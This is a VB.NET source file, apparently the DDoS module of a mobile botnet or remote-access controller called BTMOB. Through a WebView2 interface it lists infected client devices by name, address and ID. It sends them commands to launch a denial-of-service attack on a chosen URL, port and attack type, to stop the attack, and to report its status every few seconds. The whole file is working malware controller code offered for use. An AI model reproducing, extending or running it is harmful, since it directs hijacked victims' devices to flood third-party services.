Imports BTMOB.Form1
Imports Microsoft.Web.WebView2.Core
Imports MS.Internal.Text.TextInterface
Imports System.IO
Imports System.Net.Sockets
Imports System.Runtime.InteropServices
Imports System.Security.Cryptography

Public Class ddosattacker
    Public listclients As New List(Of BTClient)
    Public activedos As New List(Of String)
    'Public mobid As String

    Public Function getclient(tid As String) As BTClient
        Dim client As BTClient = listclients.FirstOrDefault(Function(c) c.mobid = tid)
        Return client
    End Function

    <ComVisible(True)>
    Public Class enghost
        Private ReadOnly main As ddosattacker
        Public Sub New(f As ddosattacker)
            main = f
        End Sub

        <DispId(1)>
        Public Sub startengine(clientId As String, Turl As String, Tport As String, ATktype As String)
            'main.LoadUpdatesForServer(serverName)
            ' main.Invoke(Sub()
            Dim client As BTClient = main.getclient(clientId)

            If client IsNot Nothing Then
                ' Found the client
                Dim chatData As New Dictionary(Of String, Object) From {
                               {"msg", ddosattack},
                               {"turl", Turl},
                               {"tport", Tport},
                               {"ttype", ATktype},
                               {"tstate", "1"}
                            }
                BTEngine.commands(chatData, client.mobid, client.Serverins.WSClient)
            Else
                Log_e("Start DDEngine", "Can't find client")
            End If
            'End Sub)

        End Sub

        <DispId(2)>
        Public Sub stopengine(clientId As String)
            'main.Invoke(Sub()
            Dim client As BTClient = main.getclient(clientId)

            If client IsNot Nothing Then
                ' Found the client
                Dim chatData As New Dictionary(Of String, Object) From {
                               {"msg", ddosattack},
                               {"tstate", "0"}
                            }
                BTEngine.commands(chatData, client.mobid, client.Serverins.WSClient)
            Else
                Log_e("Start DDEngine", "Can't find client")
            End If
            ' End Sub)
        End Sub
        <DispId(3)>
        Public Sub startdrag()
            If main Is Nothing OrElse main.IsDisposed Then Return

            If main.InvokeRequired Then
                main.BeginInvoke(CType(Sub() DoDrag(), MethodInvoker))
            Else
                DoDrag()
            End If
        End Sub

        Private isDragging As Boolean = False

        Private Sub DoDrag()
            If isDragging Then Return
            isDragging = True
            Try
                ReleaseCapture()
                SendMessage(main.Handle, WM_NCLBUTTONDOWN, HT_CAPTION, 0)
            Catch
            Finally
                isDragging = False
            End Try
        End Sub

        <DispId(4)>
        Public Sub Alert(msg As String)
            main.Invoke(Sub()
                            BTAlerter.infos(msg)
                        End Sub)
        End Sub

    End Class

    Sub New()

        ' This call is required by the designer.
        InitializeComponent()

        ' Add any initialization after the InitializeComponent() call.

    End Sub

    Private Async Sub ddosattacker_Load(sender As Object, e As EventArgs) Handles MyBase.Load
        Await ddosview.EnsureCoreWebView2Async()

        Dim currentlang As String = locallanguage()

        Dim ddosfile As String = "ddsview.html"

        File.WriteAllBytes(Path.Combine(Application.StartupPath, ddosfile), My.Resources.ddosview)
        Dim ddostxt As String = File.ReadAllText(Path.Combine(Application.StartupPath, ddosfile))
        File.WriteAllText(Path.Combine(Application.StartupPath, ddosfile), ddostxt.Replace("[LNG]", currentlang))

        Dim ddosbridge As New enghost(Me)
        AddHandler ddosview.CoreWebView2.NavigationCompleted, AddressOf updateview_NavigationCompleted

        ddosview.CoreWebView2.Navigate(New Uri(Path.Combine(Application.StartupPath, ddosfile)).AbsoluteUri)
        ddosview.CoreWebView2.AddHostObjectToScript("enghost", ddosbridge)
        ddosview.CoreWebView2.Settings.AreDefaultContextMenusEnabled = False
        ddosview.CoreWebView2.Settings.AreDevToolsEnabled = False

    End Sub
    Private Async Sub updateview_NavigationCompleted(sender As Object, e As CoreWebView2NavigationCompletedEventArgs)
        If e.IsSuccess Then
            loadclients()
            If Refworker.IsBusy Then
                Return
            End If
            Refworker.RunWorkerAsync()
        End If
    End Sub
    Private Sub loadclients()
        If listclients.Count > 0 Then
            For Each Tclient As BTClient In listclients
                Try

                    Dim js As String =
                            "addClient(" &
                            $"'{BitmapToBase64(Tclient.wallpaper)}'," &
                            $"'{Tclient.name}'," &
                            $"'{Tclient.address}'," &
                            $"'Not Active'," &
                            $"'...'," &
                            $"'{Tclient.Serverins.Sname}'," &
                            $"'{Tclient.Serverins.Scolor}'," &
                            $"'{Tclient.mobid}'," &
                            $"'...'" &
                            ");"

                    ddosview.CoreWebView2.ExecuteScriptAsync(js)

                Catch ex As Exception
                    MsgBox("loadclients error: " & ex.Message)
                End Try
            Next
        End If

    End Sub
    Private ialive As Boolean = True
    Private Sub Refworker_DoWork(sender As Object, e As System.ComponentModel.DoWorkEventArgs) Handles Refworker.DoWork
        While ialive
            Try

                If Me.IsDisposed Then
                    Exit While
                End If
                If listclients.Count > 0 Then
                    For Each cli As BTClient In listclients
                        Try
                            If Me.IsDisposed Or Not ialive Then
                                Exit While
                            End If

                            Dim chatData As New Dictionary(Of String, Object) From {
                                     {"msg", ddosattack},
                                     {"tstate", "2"}'check state
                            }
                            BTEngine.commands(chatData, cli.mobid, cli.Serverins.WSClient)

                            Threading.Thread.Sleep(1)
                        Catch ex As Exception
                            MsgBox("loadclients error: " & ex.Message)
                        End Try
                    Next
                End If

            Catch ex As Exception

            End Try
            Threading.Thread.Sleep(5000)
        End While
    End Sub

    Private Sub ddosattacker_FormClosing(sender As Object, e As FormClosingEventArgs) Handles MyBase.FormClosing
        ialive = False
        Refworker.Dispose()
    End Sub
    Public Sub updateclient(mobid As String, isActive As String, targeturl As String, Targettype As String)
        If Me.InvokeRequired Then
            Me.Invoke(Sub()
                          updateclient(mobid, isActive, targeturl, Targettype)
                      End Sub)
            Exit Sub
        Else
            Dim clijs As String =
                $"updateClientEngineRow('{mobid}'," &
                $"'{isActive}'," &
                $"'{targeturl}'," &
                $"'{Targettype}');"

            ddosview.CoreWebView2.ExecuteScriptAsync(clijs & $"updatestates('{listclients.Count}','{activedos.Count}')")

        End If
    End Sub
End Class